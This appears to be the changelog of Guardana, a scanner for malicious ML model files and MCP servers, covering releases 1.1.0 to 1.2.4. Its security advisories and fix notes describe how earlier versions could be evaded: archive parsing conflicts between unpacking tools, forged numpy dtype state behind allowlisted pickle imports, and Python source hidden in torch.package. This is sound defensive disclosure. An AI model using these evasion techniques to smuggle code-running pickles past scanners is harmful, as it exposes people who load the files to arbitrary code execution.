- **Leave directory entries out of package files.** `guardana.supply_chain.pickle_opcode` excludes zip entries ending in `/` and tar directory entries from shipped Python source and `.data/extern_modules` markers. In `1.2.3`, these entries counted as files and produced false `CRITICAL` findings. Records still count when an Info-ZIP Unicode Path gives a name without the trailing `/`, a zip name ends in `/.`, or a non-directory tar entry's name ends in `/`. Gate impact: may now pass (exit `0`) for these archives when nothing else in them is reported.

### Documentation

- **Correct the UTF-8 guidance for `bsdtar` zips.** `bsdtar` writing a zip marks non-ASCII names as UTF-8 in a UTF-8 locale. Windows `tar.exe` stored `café.pkl` as OEM code-page bytes without the zip UTF-8 flag; the tested `torch.package` zip was `indeterminate` (exit `2`) with `1.2.3`. Default-format `tar.exe` tars and PowerShell `Compress-Archive` zips marked the name as UTF-8. No behaviour changes.

### Security

- **Check archives as GNU `tar` reads them.** This high-severity advisory covers `guardana-rules` `<= 1.2.3` and is patched in `1.2.4`. `guardana.supply_chain.pickle_opcode` could report files named as archives clean while GNU `tar` wrote a `model.pkl` importing `os.system` that the rule never read. These reading conflicts are now reported unread. ([GHSA-q6pc-3q7q-xwmx](https://github.com/guardana/guardana/security/advisories/GHSA-q6pc-3q7q-xwmx))
- **Keep findings for names with lone surrogates.** This moderate-severity advisory covers `guardana-rules` `>= 0.38.0, <= 1.2.3` and is patched in `1.2.4`. A lone surrogate in a callable or source name made `guardana.supply_chain.pickle_opcode` fail while computing a digest, losing every finding for that file. Some archives passed with `fail_on_error: false`. ([GHSA-362h-4hfp-q4q2](https://github.com/guardana/guardana/security/advisories/GHSA-362h-4hfp-q4q2))

## [1.2.3] - 2026-11-15 — the fifth patch release

### Changed

- **Update transitive `opentelemetry-api` without changing package behaviour.** Only `opentelemetry-api` changes in `uv.lock` and the collector image's `deploy/docker/collector-requirements.txt`, regenerated from `uv.lock`: `1.45.1` becomes `1.45.2`, fixing GHSA-mf5v-w3w3-f6cg (CVE-2026-126360), quadratic-time `traceparent` parsing denial of service reported by `uv audit` against `1.45.1`. No Guardana package requires it directly; dependency floors remain unchanged. It is required by `fastapi`, which `guardana-server` runs on, by `mcp`, and by `google-api-core`, which `a2a-sdk` requires. Guardana code does not parse `traceparent`; FastAPI reads it through `opentelemetry-api` only with a configured OpenTelemetry tracer provider, which the collector does not configure. Dependabot pull requests #333 and #334 each changed one file, independently failing the image-requirements/lock consistency check. Gate impact: none.

### Fixed

- **Check state in pickles that import allowlisted callables.** `guardana.supply_chain.pickle_opcode` checks dtype state and object-array item counts for state applied by `BUILD` or `torch`'s `_rebuild_from_type_v2`, and `BUILD` on allowlisted classes themselves, also on the class, array or dtype a `torch` legacy persistent id carries. Previously, a pickle importing only allowlisted callables was reported clean without these checks. The `CRITICAL` finding names `numpy.dtype.__setstate__` for forged dtype state or an eight-item datetime or timedelta dtype state without its unit, `numpy.ndarray.__setstate__` for an object array given too few items, `numpy.ndarray.__new__` for an object dtype or a negative offset over a buffer, and `<module>.<class>.__setstate__`, such as `collections.Counter.__setstate__`, for state applied to an allowlisted class itself. The buffer check also covers calls made by `_rebuild_from_type_v2`. State the rule cannot judge produces a `LOW` "Unscanned model file" finding and an `unexamined_component` coverage shortfall naming the file; reading continues to find later callables. A `numpy.ndarray` call with unread arguments, an unread dtype, an offset other than 0 or strides over a buffer, or a buffer other than a byte string or `None` produces the same finding and shortfall. So do views of memory a later state may free: a `_frombuffer` call over anything but a byte string or byte array, an out-of-band buffer included; a read-only view of an array, of what a call returned or of an object the rule lost track of, such as an out-of-band buffer; and an allowlisted call that may keep views of an array, such as `list` or `collections.deque`, which iterate it, given an array, what a call returned or arguments the rule cannot read. So does state applied to an array that may already hold memory, which `numpy` frees while a view made any other way, such as the elements `dict` unpacks from a structured array, may still read it; the one state `numpy` writes for an empty array stays clean. So does state applied to what a persistent id hands back when the id's kind is neither text nor what an import made, since `torch` decodes a byte string and a one-item text array equals its text, or the id names a `torch.package` call. Calls that copy or convert an array, such as `bytes` or `str`, stay clean, as do `numpy.ndarray` calls without a buffer or with `None` and without keyword arguments. The `CRITICAL` summary format and fingerprints for files that forge no state are unchanged. Gate impact: may now fail (exit `1`): a pickle, `.npy` object array or checkpoint member that forges dtype state, omits a datetime or timedelta dtype's unit, supplies too few array items, applies `BUILD` to an allowlisted class, also one a `torch` legacy persistent id carries, or calls `numpy.ndarray` with an object dtype or a negative offset over a buffer. May now be `indeterminate` (exit `2`), unless another finding fails the run's policy: pickles with dtype fields or subarrays, unread dtype state, unread array state or items, state applied to what a call returns, calls of what a call returns, sparse tensors, unread `numpy.ndarray` buffer calls or arguments, `numpy.ndarray` buffer calls with an offset other than 0, strides or a byte array, views of out-of-band buffers or of memory a later state may free, state applied to an array that may already hold memory or to what a persistent id the rule cannot read hands back, or unread `_rebuild_from_type_v2` arguments, including dtype layouts and out-of-band arrays `numpy` writes and sparse tensors `torch` writes. scikit-learn decision trees and random forests saved with `pickle` hold a dtype with fields and gain the `LOW` unverified finding. Their existing `CRITICAL` import finding still gives exit `1`; baselining or otherwise accepting it leaves the run `indeterminate` (exit `2`) unless another finding fails the run's policy. Exclude files with `rules.paths_exclude`.
- **Handle read bounds after pickle extension codes.** `guardana.supply_chain.pickle_opcode` reports `.bin`, `.sav`, `.p`, `.model` or `.dat` files or members, and files with no suffix, unread when their streams open without `PROTO` and reads after extension codes stop at a size or opcode bound, cross a frame's end or hide an import's operands. Previously, these reads produced no finding. The archive opcode bound now names the member reaching it in the `LOW` "Unscanned model file" finding, with an `unexamined_component` coverage shortfall; previously it named the next member or reported nothing. Each unread file or member gets that finding and shortfall. Files whose first 64 KiB end inside the stream after the code are read further. A non-allowlisted import beyond that prefix produces `CRITICAL` alongside the extension code's `LOW` finding. Applying state the rule cannot prove safe now also makes an extension code count when the stream imports a callable under a real dotted name, allowlisted or not. Gate impact: may now fail (exit `1`): such files importing non-allowlisted callables past 64 KiB. May now be `indeterminate` (exit `2`), unless another finding fails the run's policy: such files or members reaching a read bound, crossing a frame's end or hiding an import's operands before showing whether they are pickles. Exclude such files with `rules.paths_exclude`.
- **Report Python source shipped in `torch.package`.** `guardana.supply_chain.pickle_opcode` names every record ending in lower-case `.py` below a package root in the file's existing `CRITICAL` finding, whether or not a load names its module. A root holds `.data/extern_modules`, matched in any case; source paths are relative to the innermost root. Name comparisons drop `.` and empty steps (from leading or doubled separators), resolve `..`, treat backslashes as separators and ignore case and Unicode normalization. Zip names are also read from the directory entry as its UTF-8 flag says, from its Info-ZIP Unicode Path, and from stored bytes as UTF-8 regardless of the flag, up to any NUL, both whole as `unzip` and `bsdtar` write them on UTF-8 file systems and cut to 511 bytes as `torch` lists them. Previously, the rule read the package's pickles but missed its source. `torch.package.PackageImporter` runs that source when a load names its module, even if the load then fails. This covers `torch.package` archives under any name the rule reads as a zip, packages inside `.zip` or `.tar` archives, compressed or not, and unpacked packages in scanned directories. Each source file in an unpacked package gets its own finding. The target's `.guardanaignore` no longer excludes `.data/extern_modules` or the package's `.py` files: both are scanned and listed in `scope.kept_models` with the matching pattern. This change is in `guardana-core`; `guardana-rules` `1.2.3` requires `guardana-core` `1.2.3`. Directories every scan skips remain unread; archive members are unaffected. The rule never imports or runs source. A zip or tar, compressed or not, holding a package root and a symbolic link, or a symbolic link named `.data` in any case, is reported unread: a `LOW` "Unscanned model file" finding and an `unexamined_component` coverage shortfall name the archive; the summary names the first link. Tar hard links count too. Unix mode identifies zip links. Unpacked package loads may follow links beyond the root, and a link named `.data` may make a root. An archive holding a package root and a non-ASCII name not marked as UTF-8 is reported unread the same way; the summary names the first such member. In a tar, this covers header and GNU long names, and PAX `path` names with `hdrcharset` `BINARY`. Unpacking tools decode these names by different code pages, so source can land below the root. `torch`'s `PackageExporter` marks every name as UTF-8. These checks leave archives without a package root unaffected unless they hold a link named `.data`. Gate impact: may now fail (exit `1`): a `torch.package` archive that ships Python source, an archive holding such a package, or a scanned directory holding an unpacked one, including when `.guardanaignore` matches its source or its `.data/extern_modules` record. May now be `indeterminate` (exit `2`) for these links or a zip or tar, compressed or not, holding a package root and a non-ASCII name not marked as UTF-8, unless another finding fails the run's policy. For unpacked packages with non-ASCII names, GNU `tar`, busybox `tar`, `git archive`, `bsdtar` with `--format ustar` or `--format gnutar`, Python's `tarfile` in USTAR or GNU format, Info-ZIP `zip` and macOS `ditto` write affected archives. Default-format `bsdtar` tars, `bsdtar` zips, default PAX `tarfile` archives and `zipfile` archives keep their verdict. Exclude affected archives with `rules.paths_exclude` (the target's `.guardanaignore` cannot exclude an archive), or scan the directory they unpack to instead. A `torch.fx` `GraphModule` saved with `torch.package` already produced a `CRITICAL` finding; its finding now also names `fx-generated/_0.py`, changing its summary and baseline fingerprint. Its earlier baseline entries no longer match. The summary format is unchanged. Use `rules.paths_exclude` to exclude these files.
- **Record directory links matched by `.guardanaignore`.** `guardana-core` records a symbolic link to a directory as a source it cannot read even when the target's `.guardanaignore` matches it. In `guardana-core` `<= 1.2.2`, that match skipped the link without a record. The target writes `.guardanaignore`; the scan does not know what lies behind the link, and `PackageImporter` lists files through directory links. This affects every scan. `rules.paths_exclude` and names of directories every scan skips still suppress the record. Gate impact: may now record an error (exit `2` under the default `fail_on_error`). Scan the link's target directly or exclude it with `rules.paths_exclude`.
- **Check archives as unpacking tools read them.** `guardana.supply_chain.pickle_opcode` reports a file named as an archive unread when unpacking tools read its members, codec or archive format differently. A `LOW` "Unscanned model file" finding and an `unexamined_component` coverage shortfall name it; the summary names the header's byte offset or the member, or says what the file holds instead. Previously, such a file could scan clean while an unpacking tool wrote a pickle the rule never read; loading it could run code. Tar checks cover size or checksum forms readers parse differently; GNU sparse fields; PAX sparse names `busybox` ignores, unless the header gives the same name or the name GNU tar and bsdtar write for a sparse file, one `GNUSparseFile.<n>` directory below the file's own; that directory alongside any link; global PAX names, sizes or layouts; PAX sizes read differently, smaller than header sizes or ignored; data on types `tarfile` treats as empty or on directories; empty or NUL-containing names or link targets; prefixes; and multiple names or extended headers. A sparse member the rule reads is still read as `tarfile` unpacks it and also receives that finding and shortfall because other tools can unpack different bytes. Members at or below symbolic or hard links make any zip or tar unread: unpacking tools may follow or replace the link. A file whose first 512-byte block is a tar header is also read as a tar even when it starts as a zip; findings from both readings are reported. Zips named `.zip`, without a suffix or named as tars are checked against a reader walking local headers. Checks cover local-header disagreements on names, flags, methods, sizes including ZIP64, Unicode paths or `libarchive` attributes; overlaps, including descriptors with 8-byte sizes whenever the local header holds a ZIP64 field; data reaching the central directory; unlisted local headers; stored data whose descriptor signature and CRC-32 match elsewhere or not at its declared end; deflate decoding failures or streams ending differently; encryption or compression other than stored or deflate requiring decoding to find an end; and exceeding the decompression bound (32 bytes for each byte of the file, and at least 64 MiB) or matching more than 100,000 descriptor signatures. Zips named as models remain read by their central directory. For `.zip`, `.tar`, `.tar.gz`, `.tgz`, `.tar.bz2`, `.tbz2`, `.tbz`, `.tar.xz` and `.txz`, in any case, checks also cover other codecs or archive formats a `tar` command reads; zip data that does not start at the first byte; gzip, bzip2 or xz data holding no tar; compressed tars whose decompressed bytes also indicate another codec or format; and files holding nothing the rule reads, except empty files or at most 1 MiB of zeros. Git LFS pointers and 7z archives retain their handling. A gzip, bzip2 or xz tar named `.zip` is read as a compressed tar. Gate impact: may now fail (exit `1`) for a file that starts as a zip and whose tar reading holds a pickle importing a non-allowlisted callable, or a gzip, bzip2 or xz tar named `.zip` holding one. May now be `indeterminate` (exit `2`) for these unread files or a tar whose model member is stored sparse, unless another finding fails the run's policy.

### Security

- **Check state behind allowlisted pickle imports.** This high-severity advisory covers `guardana-rules` `<= 1.2.2` and is patched in `1.2.3`. `guardana.supply_chain.pickle_opcode` missed state applied by `BUILD` or `torch`'s `_rebuild_from_type_v2`, object-array item lists, `numpy.ndarray` buffer calls and views of an array's memory a later state frees. Pickles importing only allowlisted callables were reported clean without those checks. ([GHSA-37fp-38w6-68r9](https://github.com/guardana/guardana/security/advisories/GHSA-37fp-38w6-68r9))
- **Report Python source shipped in `torch.package`.** This high-severity advisory covers `guardana-rules` `<= 1.2.2` and is patched in `1.2.3`. `guardana.supply_chain.pickle_opcode` read package pickles but missed shipped Python source. Archives whose pickles imported only allowlisted callables scanned clean. Loading such an archive with `PackageImporter(...).load_pickle(...)` ran that source. ([GHSA-6j7p-83qv-2rw2](https://github.com/guardana/guardana/security/advisories/GHSA-6j7p-83qv-2rw2))
- **Check archives as unpacking tools read them.** This high-severity advisory covers `guardana-rules` `<= 1.2.2` and is patched in `1.2.3`. `guardana.supply_chain.pickle_opcode` could report files named as archives clean when unpacking tools read their members, codec or archive format differently, an interpretation conflict. Those tools could write a pickle the rule never read; loading it could run code. ([GHSA-5gx6-4w58-xcq2](https://github.com/guardana/guardana/security/advisories/GHSA-5gx6-4w58-xcq2))

## [1.2.2] - 2026-11-09 — the fourth patch release

### Changed

- **Update collector, development and workflow dependencies without changing package behaviour.** The collector's `pydantic` moves from `2.14.1` to `2.14.3` (`pydantic-core` from `2.50.1` to `2.50.4`) and `psycopg[binary]` from `3.3.6` to `3.3.8` in `uv.lock` and the collector image's `deploy/docker/collector-requirements.txt`, regenerated from `uv.lock`. `guardana-server` requires `pydantic>=2.14.3`, up from `>=2.14.0`, and `psycopg[binary]>=3.3.8`, up from `>=3.3.6`. Development-only type stubs `types-pyyaml` move to `6.0.12.20261103`. The release workflow uses `docker/login-action` `4.8.0`; the CodeQL and Scorecard workflows and the composite action's SARIF upload in `action.yml` use `github/codeql-action` `4.39.3`. The composite action's inputs are unchanged. These updates came from Dependabot pull requests #310–#314. Gate impact: none.
- **Compare saved runs by key path and require whole output lines in `.github/workflows/proofs.yml` (#318).** This manually dispatched workflow is maintainer tooling only. Its summary, `scripts/proofs/summary.py`, now compares every key path in the first-run cells' saved runs, `first-run-before.json` and `first-run-after.json`, across the whole document, except the run id, the run's timestamps, its wall time, how the run was started and the deployment commit, which differ between cells by design. Previously, it compared a list of fields, so differences outside that list could go unnoticed. A key present in one cell and absent in another counts as a difference; the summary names the first differing key path and how many more differ. Expected output in the customization, pilot, regression and recovery proofs must now match a whole output line: `10 with problems` no longer satisfies `0 with problems`, and `1.2.0rc1` no longer satisfies `1.2.0`. A few checks keep partial matches where the rest of the line is a pack name, a database driver's message or a migration name. A `*.json` entry in the records that is a directory or cannot be read is reported once as a problem naming its cell, and the summary fails; previously, a directory named `*.json` stopped the summary with an error that named no cell. No package changes. May now fail: a proofs run whose first-run cells saved runs that differ in any compared key, or whose output only contained an expected line inside a longer one.

### Fixed

- **Read HTTP status before JSON-RPC error codes in the MCP session and task probes (#321, #317).** For `guardana.mcp.session_binding`, when `server/discover` lists no older revision, the probe sends one `initialize` over the `2025-11-25` wire to ask whether the server still offers it. JSON-RPC `-32601`, or a `-32022` naming no older revision, at HTTP `407`, `408`, `425`, `429` or a `5xx` now makes the result `inconclusive`, naming the status and error code; before, it meant modern-only and the rule was skipped `not_applicable`. A `407`, a busy status or a server error says who may ask or that the server failed, not which revision it offers. The same codes at `200` still mean modern-only (`not_applicable`); `401` and `403` remain `inconclusive`. For `guardana.mcp.task_identity`, an anonymous `tasks/list` answered with `-32601` at `407`, `408`, `425`, `429` or a `5xx` now makes the result `inconclusive`, naming the status; before, it meant an unknown method, skipped `not_offered` when the server declared no tasks. A `tasks/list` answered `401` or `403` now counts as refused whatever its body carries: the conforming answer, which reports nothing. Before, `-32601` in that body meant an unknown method, skipped `not_offered` when the server declared no tasks and `inconclusive` when it declared them. Both checks read the status before the JSON-RPC error code, as `server/discover` already does. `docs/usage-probe.md` names the statuses at which `-32601` counts as a missing method, including for `server/discover` (#317). Gate impact: may now fail (`indeterminate`, exit `2`) under `fail_on.fail_on_inconclusive: true`, which the `monitor` and `release` presets set, when a server answers those requests with those codes at `407`, `408`, `425`, `429` or a `5xx`. May now pass: a probe whose anonymous `tasks/list` was refused with `401` or `403` carrying `-32601`.

## [1.2.1] - 2026-11-08 — the third patch release

### Changed

- **Update build, container and development dependencies without changing package behaviour.** `hatchling` moves from `1.32.4` to `1.33.0` for `guardana-core`, `guardana-rules`, `guardana-cli`, `guardana-report`, `guardana-server`, the examples and the container image build. `guardana-reference-pack` moves from `0.1.5` to `0.1.6` because its archives change with the build backend; each changed pack gets a new version so different archives never share a version. The collector image's `anyio` moves from `4.14.2` to `4.16.0` and `starlette` from `1.3.1` to `1.10.0` in `deploy/docker/collector-requirements.txt`, regenerated from `uv.lock`; `starlette` releases before `1.7.0` import an `anyio` name that `4.15` deprecates. Both images' base `python:3.13-slim-bookworm` moves to a new digest. Installing from PyPI is unchanged: no package's runtime requirements changed. Development updates include the test dependency `a2a-sdk[http-server]` from `1.2.3` to `1.3.0`, hypothesis, mypy `2.4.1`, pytest `9.2.0` and ruff `0.17.3`; workflows and the composite action use `astral-sh/setup-uv` `v10.3.3` and `actions/download-artifact` `v8.0.2`. These updates came from Dependabot pull requests #271–#279. Gate impact: none.
- **Compare saved runs across first-run cells and require whole README output lines in `.github/workflows/proofs.yml` (#300).** The manually dispatched workflow's summary compares `first-run-before.json` and `first-run-after.json` across Linux, macOS and Windows, pip and uv, and Python `3.11` and `3.13`: the run's target ref and fingerprint, scanned files, observation refs, and every finding's rule, location and fingerprint. It names a cell whose saved run differs from the one most cells hold and fails the summary; a missing or unreadable saved run also fails it. An expected line from the starter README must match a whole output line, because `— weights.pkl.bak` previously satisfied `— weights.pkl`. No package changes. May now fail: a proofs run whose cells saved different runs, whose saved runs are missing or unreadable, or whose output contains an expected line only as part of a longer line.
- **Keep checking release state when `gh` stops watching before checks finish.** In `scripts/release.py`, if `gh` stops watching the release pull request's checks or the CI run on the merge commit before they finish, the script reads the check state again every 30 seconds until it is final, for up to an hour. It merges and tags only when that state is green, stops on a failure, and stops without merging or tagging if no final state arrives. Before, it watched twice and then stopped, leaving a half-finished release to complete by hand. No package changes.
- **Retry PyPI version lookups that return `404` after a release.** `scripts/reproduce_release.py`, run by `.github/workflows/reproducibility.yml`, asks again every 20 seconds when PyPI's per-version JSON returns `404` for a version the release published: the five packages, and the reference pack when published. It asks each version at most 6 times, and one run waits at most 100 seconds however many versions are missing. A version still missing stays `NOT CHECKED` with exit status `2`; the reason states how often it asked and how long it waited. Any other answer, including another HTTP error or a file that differs, is not retried. A reference pack the release did not publish is still asked once and stays `NOT PUBLISHED`. The workflow starts seconds after the publish job, before PyPI lists the new version, and previously failed until re-run by hand. No package changes.

### Fixed

- **Count HTTP `407` from `server/discover` as failed discovery whatever JSON-RPC error its body carries (#298).** A `407` is a proxy asking for credentials and says nothing about which revision the server speaks, like a `401` or `403`; before, a `407` carrying `-32601` was read as a server without the method, a fallback that had not failed. `Negotiation.fallback.failed` is now true in that case, which an extension rule reading `Negotiation` can see. Built-in verdicts do not change: with a credential configured, any `401`, `403` or `407` already failed the request before its body was read, so `guardana.mcp.cache_scope` was already inconclusive; without a credential, the rule stops at the handshake on a credential-gated server and returns early on an open one. `docs/usage-probe.md` lists `407` among the refusals. Gate impact: none for built-in rules.
- **Finish applying `1.2.0`'s relative file path spelling to error sources and assessment subjects (#299).** `errors[].source` written by `guardana import-observations` and by `guardana analyze-trace` for an unreadable record (`<file>:<line>`) now names a relative file with `/` on Windows, as the run's target and findings already do. An assessment's `assessments[].subject_ref` naming a scanned tree now matches the saved run's target: relative to the working directory and with `/`. Before, it kept the path as given, so a Python rule recording a measurement over `guardana scan` could retain the absolute checkout path the rest of the run had dropped; no built-in rule records measurements over a scanned tree. Migrating a schema-18 saved run over files or a trace also rewrites `assessments[].subject_ref`, alongside the refs `1.2.0` already rewrote. A recording's subject is a label and keeps a backslash. Neither field enters a finding fingerprint, a baseline or a `guardana diff` identity, so the run schema stays at 19. JUnit output prints the subject. Gate impact: none.

## [1.2.0] - 2026-11-06 — the second minor release

### Added

- **Support `NotApplicable` and `NotOffered` from `guardana.core.rule` in the extension contract.** `docs/extending.md`, `docs/writing-rules.md` and `docs/python-api.md` already told rule authors to raise them, but they were outside the supported surface (#288). `docs/generated/api-surface.json` lists them and compatibility tests pin them.
- **Warn when a collector accepts a retry without comparing its content.** `--reporter` runs name the run when the acknowledgement says `"compared": false`, because runs stored before migration `0009` accept retries with different content without comparison (#289). The submission still counts as delivered and no exit code changes. An acknowledgement with `"compared": true`, with `null` for a new run, or without the field from an older collector produces no warning.

### Changed

- **The reference pack `guardana-reference-pack` is now version `0.1.5`.** Its supported-surface test (`examples/reference_pack/tests/test_reference_surface.py`) lists `NotApplicable` and `NotOffered` (#288).
- **Write relative file paths with `/` on every platform in saved runs, SARIF and baselines (#167).** This includes paths under and outside the working directory, trace sources, `import-observations` references and Python API runs without `relative_to`; Linux and macOS paths and fingerprints stay unchanged, and drive-absolute, rooted and UNC paths keep their form; run schema 19 migrates relative paths containing `\` and no `/` from schema 18 and earlier only for file or trace targets, including finding channels, observations, scope paths, path-named shortfalls and `run.target.ref`, recomputing `run.target.fingerprint` only when it was derived from the target's kind and ref; other targets' refs remain labels; version-1 and version-2 Windows waivers with `\` and no `/` in their location, or no location, also match through the finding's Windows-spelled fingerprint unless a finding carries that fingerprint itself; `guardana baseline update` preserves the reason, approver and expiry when rewriting a waiver, removes it with a message if another active waiver already waives the finding, and writes version 3 unless an unrewritten Windows waiver remains. Older documents do not record their platform, so a Linux or macOS file named `foo\bar.pkl` is read as a Windows path: migration names it `foo/bar.pkl`, and `guardana diff` against a new run of the unchanged tree reports its findings as gone and new and exits `1`; a version-2 waiver can waive the same rule's same evidence at `foo/bar.pkl` while no finding carries its own fingerprint, and `guardana baseline update` removes it once the file is fixed. Gate impact: on Windows, relative-path finding fingerprints, SARIF `guardanaFingerprint/v1` and `artifactLocation.uri`, and the collector's finding identity change, so code-scanning tools or collectors comparing earlier Windows runs see those findings as new; releases before this one refuse a version-3 baseline with exit `3` and a schema-19 run.

### Fixed

- **Report source null bytes as Python parse problems on every interpreter.** Wherever the byte sits, including beside an unusable coding line or in a UTF-16 file, the message is `cannot be parsed as Python: source code cannot contain null bytes` (#287). Previously, `tokenize.detect_encoding` on Python `3.14` led to `declares an encoding that cannot be used` for a null byte in the first two lines; Python `3.11` to `3.13` reported a parse problem for most such files but an encoding problem beside an unusable coding line or in a UTF-16 file. The file stays unread, so only the message changes and no verdict changes.
- **Report inconclusive when discovery fails before a credential-gated server answers the older handshake.** `guardana.mcp.cache_scope` names the failure after a `2025-11-25` handshake: a timeout or no reply; a `401`, `403` or `407`; a `408`, `425`, `429` or `5xx` whatever JSON-RPC error it carries; a reply that is not JSON-RPC; a `400`, `404` or `405` whose body could not be read whole or holds a malformed `error` member; a result whose `supportedVersions` names no revision; or any other JSON-RPC error, such as `-32603`, `-32022` naming no revision, or a server's own code. The result stays skipped `not_applicable` for `-32601`; `-32600` or `-32602` at a `2xx` or `400`; `-32000` at a `400` (the Python SDK answers `-32600` and the TypeScript SDK `-32000` to a request without a session); a `400`, `404` or `405` read whole with no JSON-RPC error; or a result without `supportedVersions`. It read skipped `not_applicable` before, which `fail_on_skipped` does not refuse. `Negotiation` records the fallback reason in `fallback`, and `ScriptedMcpServer` takes `discover_status`. Gate impact: a run under `fail_on_inconclusive` over such a server ends `indeterminate` (exit `2`) where it passed, including a legacy server whose answer to `server/discover` is none of those listed as staying `not_applicable`, such as a `422`.

### Security

- **MCP verification gaps reported as inconclusive.** This low-severity advisory covers `guardana-core` and `guardana-rules` `<= 1.1.0` and is patched in `1.2.0`. From `0.39.0`, an MCP server under test could have `guardana.mcp.session_binding` report nothing after an unread or unparsed `400`, `404` or `405`. A credential-gated server listing a modern revision Guardana does not speak could also have `guardana.mcp.cache_scope` report nothing. Both cases are reported as inconclusive since `1.1.0`. In `1.1.0` only, `guardana.mcp.cache_scope` read skipped `not_applicable` after `server/discover` failed through a timeout, a `5xx`, a `429`, a reply that is not JSON-RPC, or a similar failure, and the credential-gated server then answered the `2025-11-25` handshake; that case is reported as inconclusive since `1.2.0`. ([GHSA-4gqj-j3wj-4m2p](https://github.com/guardana/guardana/security/advisories/GHSA-4gqj-j3wj-4m2p))

## [1.1.0] - 2026-11-02 — the first minor release

### Added

- **Add the names needed to build a `Verifier` and test generated packs to the supported surface.** The Python facade includes `PluginTrust` and `PluginMode` from `guardana.core.plugins` and `load_profile` from `guardana.core.profile`; the extension contract includes `read_source` from `guardana.core.source`, `display_url` from `guardana.core.target`, `RuleDirLoad` from `guardana.core.registry` and `CheckError` from `guardana.core.report` (#213). The generated pack's `provide_rules()` reads `errors` from the `RuleDirLoad` that `Registry.load_yaml_rule_dirs` returns, and `source` and `reason` from each `CheckError` in it. The conformance kit also includes the names the tests `guardana new-pack` writes import: `EXTENSION_API_VERSION`, `PackManifest`, `Registered`, `check_pack`, `installed_manifests` and `load_manifest` from `guardana.core.pack`, `verify_rules` from `guardana.core.rule.verify`, and `register_all` from `guardana.core.taxonomy`, because a generated pack pins `guardana-core` up to the next major and its tests must import only names a minor release keeps. It also includes the result models those tests read: `PackCheck` from `guardana.core.pack` for `ok` and `problems`, `RuleVerification` from `guardana.core.rule.verify` for `rule_id`, `gaps`, `failed`, `errored` and `is_proven`, and `FixtureResult` from `guardana.core.rule.verify` for `fixture`, because renaming one of those members would break generated suites within the pinned range while the function signatures stayed the same. Their signatures, fields and properties are recorded in `docs/generated/api-surface.json` and pinned by compatibility tests, so incompatible changes require a major release; a test checks that every name the first `docs/python-api.md` example imports is in the supported surface, and another checks that every member the whole generated pack reads from `RuleDirLoad`, `CheckError`, `PackCheck`, `RuleVerification` and `FixtureResult` is recorded in the supported surface.
- **Let rules report that a target holds nothing of the kind they grade.** A rule raises `NotApplicable(detail)` from `guardana.core.rule` before reporting, for example when a protocol revision has no field it reads; the run records it as skipped `not_applicable`, the same reason a rule whose `not_applicable_to` names a reason already gets: neither a coverage gap nor a check that ran; raising it after yielding a finding or recording a measurement is a rule error, `raised NotApplicable after reporting`, and keeps what was reported (#211). `NotOffered` still means the target lacks what the check needs, a coverage gap; an inconclusive verdict still means the rule asked and could not tell. `FixtureOutcome.NOT_APPLICABLE` (`not_applicable`) makes `guardana rule test` report such a sample as `not_applicable`, never `clean`; no rule must declare one, and it cannot replace a `finding`, `clean` or `inconclusive` sample; `--write-corpus` leaves it out and counts it as `not applicable (the sample holds nothing the rule grades)`.

### Changed

- **Skip servers that declare no tasks when `tasks/list` returns HTTP `400` without a JSON-RPC error.** `guardana.mcp.task_identity` now treats this as an unknown method and reports `not_offered` with a coverage gap instead of `inconclusive` (#212), provided the body was read whole and is plain text (including empty) or a JSON object without an `error` member; JSON-RPC `-32601` behaves as before, while a `400` carrying another JSON-RPC error or whose body could not be read whole or parsed, `404`, `405`, a `5xx`, any other answer, or a declared `tasks.list` answered `400` stays `inconclusive`. May now pass: with `fail_on_inconclusive` on and `fail_on_skipped` off, a probe of such a server that ended `indeterminate` over this check no longer does. May now fail: with `fail_on_skipped` on, the same probe now ends `indeterminate` over the coverage gap.
- **Pin new packs up to the next major release.** `guardana new-pack` now writes `guardana-core>=<version>,<2`, from the version that wrote the pack up to the next major instead of the next minor (#213). Everything the generated pack imports is now in the supported surface: the target uses supported names including `read_source`, and the generated tests import `Registry` and `RuleContext` from `guardana.core` and names from `guardana.core.pack`, `guardana.core.rule.verify` and `guardana.core.taxonomy` covered by the conformance kit. A test checks the whole scaffold, `src` and `tests`, against the supported surface. Gate impact: none; packs written earlier keep their own pin.
- **The reference pack `guardana-reference-pack` is now version `0.1.4`.** Its supported-surface test (`examples/reference_pack/tests/test_reference_surface.py`) lists the names this release adds: `PluginMode`, `PluginTrust`, `load_profile`, `read_source` and `display_url` (#213). This changes its archives, so the pack moves from `0.1.3`; each changed pack gets a new version so different archives never share a version.
- **Skip `guardana.mcp.cache_scope` and `guardana.mcp.session_binding` when their checks do not apply.** `guardana.mcp.cache_scope` on a server that gates its tool listing behind a credential and answered in `2025-11-25`, and `guardana.mcp.session_binding` on a server that negotiated `2026-07-28` and offers no earlier revision with protocol sessions, end skipped `not_applicable` with a detail naming the revision; on a server open to callers with no credential, `guardana.mcp.cache_scope` still runs and reports nothing, as before; when the credential-gated server also lists a modern revision guardana does not speak, `guardana.mcp.cache_scope` reports an inconclusive result instead, naming that revision, because what the server declares to modern clients was not read. Both previously ran and reported nothing, obscuring "checked, nothing wrong" versus "nothing to check"; each moves from `rules_run` to `rules_skipped` in the saved run and counts as skipped in the human summary, which now names each rule skipped `not_applicable` after `Not applicable to the target:`, with no schema changes because the run and collector envelope already support this reason (#211). Gate impact: unchanged while any other selected rule reaches a conclusion: a finding, a waived finding, or a clean result (ran and left no unverified result), because `not_applicable` is not a coverage gap and neither `fail_on_skipped` nor `--preset release` refuses it. May now fail: a run whose selected rules all end `not_applicable`, or where every other selected rule ended unverified, verified nothing and ends `indeterminate` (exit `2`) where a clean `guardana.mcp.cache_scope` or `guardana.mcp.session_binding` used to let it pass.
- **Exclude rules that reported nothing and became inapplicable from `coverage_lost` in `guardana diff`.** A rule that ran in the first run with no finding, unverified result, waived finding, measured case (assessment) or suite conclusion and was skipped `not_applicable` in the second gets a note naming the rule and the skip's detail instead; a server moving from dual-era to modern-only can make `guardana.mcp.session_binding` stop applying, changing what can be checked, not what was checked (#211). A rule that reported anything, measured cases or concluded a suite in the first run remains `coverage_lost`, because a finding disappearing when the rule stops applying is not a fix; a rule skipped for any other reason remains `coverage_lost`. Gate impact: May now pass: a `diff` whose only regression was such a `coverage_lost`.
